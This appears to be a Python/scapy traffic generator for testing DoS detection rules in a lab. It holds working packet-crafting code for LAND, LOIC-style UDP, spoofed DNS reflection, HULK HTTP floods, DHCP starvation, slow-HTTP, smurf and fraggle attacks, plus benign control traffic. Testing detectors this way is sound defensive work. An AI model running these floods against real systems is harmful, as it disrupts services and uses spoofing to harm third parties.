#!/usr/bin/env python3
# Source-faithful emulators / crafted generators for MMT-G1 DoS rule testing (issue #91 batch 2).
# NOT the real tools (those are run directly via hping3/goldeneye/slowloris/pig). Each mode reproduces
# only the wire marker a detector keys on, per the tool source cited in the lab README. Lab hosts only.
import sys, time, os
from scapy.all import (Ether, IP, UDP, TCP, ICMP, DNS, DNSQR, Raw, BOOTP, DHCP,
                       sendp, conf, get_if_hwaddr, RandMAC)
conf.verb = 0
IFACE = os.environ.get("IFACE", "eth0")
VIP   = os.environ.get("VIP", "203.0.113.66")     # victim
AIP   = os.environ.get("AIP", "203.0.113.67")     # this attacker
BCAST = os.environ.get("BCAST", "203.0.113.95")   # /27 broadcast
N     = int(os.environ.get("N", "400"))
try:    AMAC = get_if_hwaddr(IFACE)
except Exception: AMAC = "02:00:00:00:00:67"
VMAC  = os.environ.get("VMAC", "02:00:00:00:00:66")
BMAC  = "ff:ff:ff:ff:ff:ff"

def land():
    # LAND attack (hping3): SYN whose src==dst and sport==dport == the victim itself.
    p = Ether(src=AMAC,dst=VMAC)/IP(src=VIP,dst=VIP)/TCP(sport=80,dport=80,flags="S",seq=0)
    sendp([p]*max(N,20), iface=IFACE, inter=0.0005)

def loic_udp():
    # LOIC TCP/UDP message field default (frmMain.Designer.cs:413) is "U dun goofed".
    msg = b"U dun goofed"
    pkts=[Ether(src=AMAC,dst=VMAC)/IP(src=AIP,dst=VIP)/UDP(sport=1024+(i%4000),dport=80)/Raw(msg)
          for i in range(N)]
    sendp(pkts, iface=IFACE, inter=0.0006)

def loic_udp_benign():
    pkts=[Ether(src=AMAC,dst=VMAC)/IP(src=AIP,dst=VIP)/UDP(sport=1024+i,dport=53)/Raw(b"ok")
          for i in range(5)]
    sendp(pkts, iface=IFACE, inter=0.2)

def dnsdrdos():
    # nullsecurity dnsdrdos: spoofed-source UDP DNS query, ip.ttl=64, udp.checksum=0,
    # dns id=htons(getpid()) constant per run, qtype A (htons(1)), qclass IN, rd=1.
    spoof = os.environ.get("SPOOF", VIP)   # victim address is spoofed as source (reflection)
    dom   = os.environ.get("DOMAIN", "example.invalid")
    tid   = 0x1234
    resolvers = ["203.0.113.70","203.0.113.71","203.0.113.72","203.0.113.73","203.0.113.74",
                 "203.0.113.75","203.0.113.76","203.0.113.77","203.0.113.78","203.0.113.79"]
    pkts=[]
    for i in range(N):
        d=DNS(id=tid, rd=1, qd=DNSQR(qname=dom, qtype="A", qclass="IN"))
        rsv=resolvers[i % len(resolvers)]
        pkts.append(Ether(src=AMAC,dst=VMAC)/IP(src=spoof,dst=rsv,ttl=64)/UDP(sport=(i%60000)+1024,dport=53,chksum=0)/d)
    sendp(pkts, iface=IFACE, inter=0.0006)

def hulk():
    # HULK (Barry Shteiman) marker set, sent over REAL TCP connections to the victim so the
    # stream is dissected: GET /?<ascii>=<ascii>, UA from a fixed list, Cache-Control:no-cache,
    # Accept-Charset ISO-8859-1,utf-8;q=0.7,*;q=0.7, Keep-Alive 110-120, Connection: keep-alive,
    # Referer from google/usatoday/aol. One request per connection.
    import random, socket
    UAS=["Mozilla/5.0 (X11; U; Linux x86_64; en-US; rv:1.9.1.3) Gecko/20090913 Firefox/3.5.3",
         "Mozilla/4.0 (compatible; MSIE 8.0; Windows NT 6.1; WOW64; Trident/4.0; SLCC2; .NET CLR 2.0.50727; InfoPath.2)",
         "Opera/9.80 (Windows NT 5.2; U; ru) Presto/2.5.22 Version/10.51"]
    REFS=["http://www.google.com/?q=","http://www.usatoday.com/search/results?q=","http://engadget.search.aol.com/search?q="]
    def blk(n): return "".join(chr(random.randint(65,90)) for _ in range(n))
    sent=0
    for i in range(N):
        q="/?%s=%s"%(blk(random.randint(3,10)),blk(random.randint(3,10)))
        req=("GET %s HTTP/1.1\r\nUser-Agent: %s\r\nCache-Control: no-cache\r\n"
             "Accept-Charset: ISO-8859-1,utf-8;q=0.7,*;q=0.7\r\nReferer: %s%s\r\n"
             "Keep-Alive: %d\r\nConnection: keep-alive\r\nHost: %s\r\n\r\n"%(
             q, random.choice(UAS), random.choice(REFS), blk(random.randint(5,10)),
             random.randint(110,120), VIP)).encode()
        try:
            s=socket.create_connection((VIP,80),timeout=2); s.sendall(req)
            try: s.recv(256)
            except Exception: pass
            s.close(); sent+=1
        except Exception: pass
    print("done hulk sent=%d"%sent, flush=True)

def http_benign():
    import socket
    sent=0
    for i in range(6):
        req=("GET /index.html HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
             "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36\r\n"
             "Accept: text/html\r\nConnection: keep-alive\r\n\r\n"%VIP).encode()
        try:
            s=socket.create_connection((VIP,80),timeout=2); s.sendall(req)
            try: s.recv(512)
            except Exception: pass
            s.close(); sent+=1
        except Exception: pass
        time.sleep(0.15)
    print("done http_benign sent=%d"%sent, flush=True)

def dns_benign():
    pkts=[Ether(src=AMAC,dst=VMAC)/IP(src=AIP,dst="203.0.113.70")/UDP(sport=3000+i,dport=53)/DNS(id=i,rd=1,qd=DNSQR(qname="good%d.invalid"%i,qtype="A")) for i in range(5)]
    sendp(pkts, iface=IFACE, inter=0.2)

def syn_benign():
    # a few complete handshakes with normal options (MSS, SACK, wscale) -> data_offset>5
    pkts=[]
    for i in range(6):
        sp=4000+i
        opts=[('MSS',1460),('SAckOK',b''),('Timestamp',(123,0)),('NOP',None),('WScale',7)]
        pkts += [Ether(src=AMAC,dst=VMAC)/IP(src=AIP,dst=VIP)/TCP(sport=sp,dport=80,flags="S",seq=1,options=opts),
                 Ether(src=VMAC,dst=AMAC)/IP(src=VIP,dst=AIP)/TCP(sport=80,dport=sp,flags="SA",seq=9,ack=2,options=opts),
                 Ether(src=AMAC,dst=VMAC)/IP(src=AIP,dst=VIP)/TCP(sport=sp,dport=80,flags="A",seq=2,ack=10)]
    sendp(pkts, iface=IFACE, inter=0.15)

def icmp_benign():
    pkts=[Ether(src=AMAC,dst=VMAC)/IP(src=AIP,dst=VIP)/ICMP(type=8,id=1,seq=i)/Raw(b"ping") for i in range(5)]
    sendp(pkts, iface=IFACE, inter=0.2)

def browser_burst():
    # a browser-style page load: ~45 quick keep-alive GETs to one server within ~1s (below the
    # 80/s HTTP-flood threshold), to show the threshold separates a page load from an application flood.
    import socket
    sent=0
    for i in range(45):
        req=("GET /asset%d.css HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
             "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36\r\nAccept: */*\r\n"
             "Connection: keep-alive\r\n\r\n"%(i,VIP)).encode()
        try:
            s=socket.create_connection((VIP,80),timeout=2); s.sendall(req)
            try: s.recv(256)
            except Exception: pass
            s.close(); sent+=1
        except Exception: pass
    print("done browser_burst sent=%d"%sent, flush=True)

def dhcp_starvation():
    # DHCP starvation (DHCPig / yersinia): flood BOOTP/DHCP DISCOVERs each with a DIFFERENT random
    # client MAC (chaddr), broadcast, to exhaust the server's address pool. (DHCPig legacy pig.py:
    # Ether(dst=ff..)/IP(0.0.0.0->255.255.255.255)/UDP(68->67)/BOOTP(chaddr=random)/DHCP discover.)
    import time as _t
    cnt=int(os.environ.get("DHCP_N","45")); iv=float(os.environ.get("DHCP_IV","0.3"))
    for i in range(cnt):
        m=str(RandMAC())
        p=(Ether(src=m,dst="ff:ff:ff:ff:ff:ff")/IP(src="0.0.0.0",dst="255.255.255.255")/
           UDP(sport=68,dport=67)/BOOTP(op=1,chaddr=bytes.fromhex(m.replace(":","")),xid=i,flags=0x8000)/
           DHCP(options=[("message-type","discover"),("param_req_list",[1,3,6]),"end"]))
        sendp(p, iface=IFACE, verbose=0); _t.sleep(iv)

def dhcp_benign():
    # a few ordinary DHCP requests from ONE client MAC (normal host boot/renew)
    m="02:00:00:00:00:aa"
    pkts=[]
    for i,t in enumerate(["discover","request","discover"]):
        pkts.append(Ether(src=m,dst="ff:ff:ff:ff:ff:ff")/IP(src="0.0.0.0",dst="255.255.255.255")/
                    UDP(sport=68,dport=67)/BOOTP(op=1,chaddr=bytes.fromhex(m.replace(":","")),xid=100+i,flags=0x8000)/
                    DHCP(options=[("message-type",t),"end"]))
    sendp(pkts, iface=IFACE, inter=0.3)

def slowhttp():
    # slowhttptest-faithful: open many connections, send a partial request header block that is NEVER
    # completed (no final CRLF), carrying the tool's Referer marker and X- padding headers, and hold.
    # slowhttptest.cc: Referer "TESTING_PURPOSES_ONLY" (v1.8+), header_prefix "X-". Marker in tcp.p_payload.
    import socket
    socks=[]
    for i in range(60):
        try:
            s=socket.create_connection((VIP,80),timeout=2)
            s.sendall(("GET /?%d HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_9_2)\r\n"
                       "Referer: TESTING_PURPOSES_ONLY\r\nContent-Length: 4096\r\n"%(i,VIP)).encode())
            socks.append(s)
        except Exception: pass
    time.sleep(1.0)
    for s in socks:
        try: s.sendall(b"X-%d: %d\r\n" % (1000+len(socks), 42))   # drip one padding header, still no CRLFCRLF
        except Exception: pass
    time.sleep(0.5)
    for s in socks:
        try: s.close()
        except Exception: pass
    print("done slowhttp conns=%d"%len(socks), flush=True)

def slow_benign():
    # ordinary complete keep-alive requests (what a normal client sends on a kept-open connection)
    import socket
    s=None
    try:
        s=socket.create_connection((VIP,80),timeout=2)
        for i in range(5):
            s.sendall(("GET /p%d HTTP/1.1\r\nHost: %s\r\nUser-Agent: curl/8.4.0\r\nAccept: */*\r\nConnection: keep-alive\r\n\r\n"%(i,VIP)).encode())
            try: s.recv(256)
            except Exception: pass
            time.sleep(0.2)
    except Exception: pass
    if s:
        try: s.close()
        except Exception: pass
    print("done slow_benign", flush=True)

def smurf_directed():
    pkts=[Ether(src=AMAC,dst=VMAC)/IP(src=VIP,dst="203.0.113.255")/ICMP(type=8,id=1,seq=i)/Raw(b"x") for i in range(200)]
    sendp(pkts, iface=IFACE, inter=0.001)

def fraggle_directed():
    pkts=[Ether(src=AMAC,dst=VMAC)/IP(src=VIP,dst="203.0.113.255")/UDP(sport=1024+i,dport=19)/Raw(b"x") for i in range(200)]
    sendp(pkts, iface=IFACE, inter=0.001)

MODES=dict(land=land, smurf_directed=smurf_directed, fraggle_directed=fraggle_directed, slowhttp=slowhttp, slow_benign=slow_benign, dhcp_starvation=dhcp_starvation, dhcp_benign=dhcp_benign, browser_burst=browser_burst, loic_udp=loic_udp, loic_udp_benign=loic_udp_benign, dnsdrdos=dnsdrdos,
           hulk=hulk, http_benign=http_benign, dns_benign=dns_benign, syn_benign=syn_benign, icmp_benign=icmp_benign)
if __name__=="__main__":
    m=sys.argv[1]
    if m not in MODES: sys.exit("unknown mode "+m)
    time.sleep(1.5)
    MODES[m]()
    print("done "+m, flush=True)
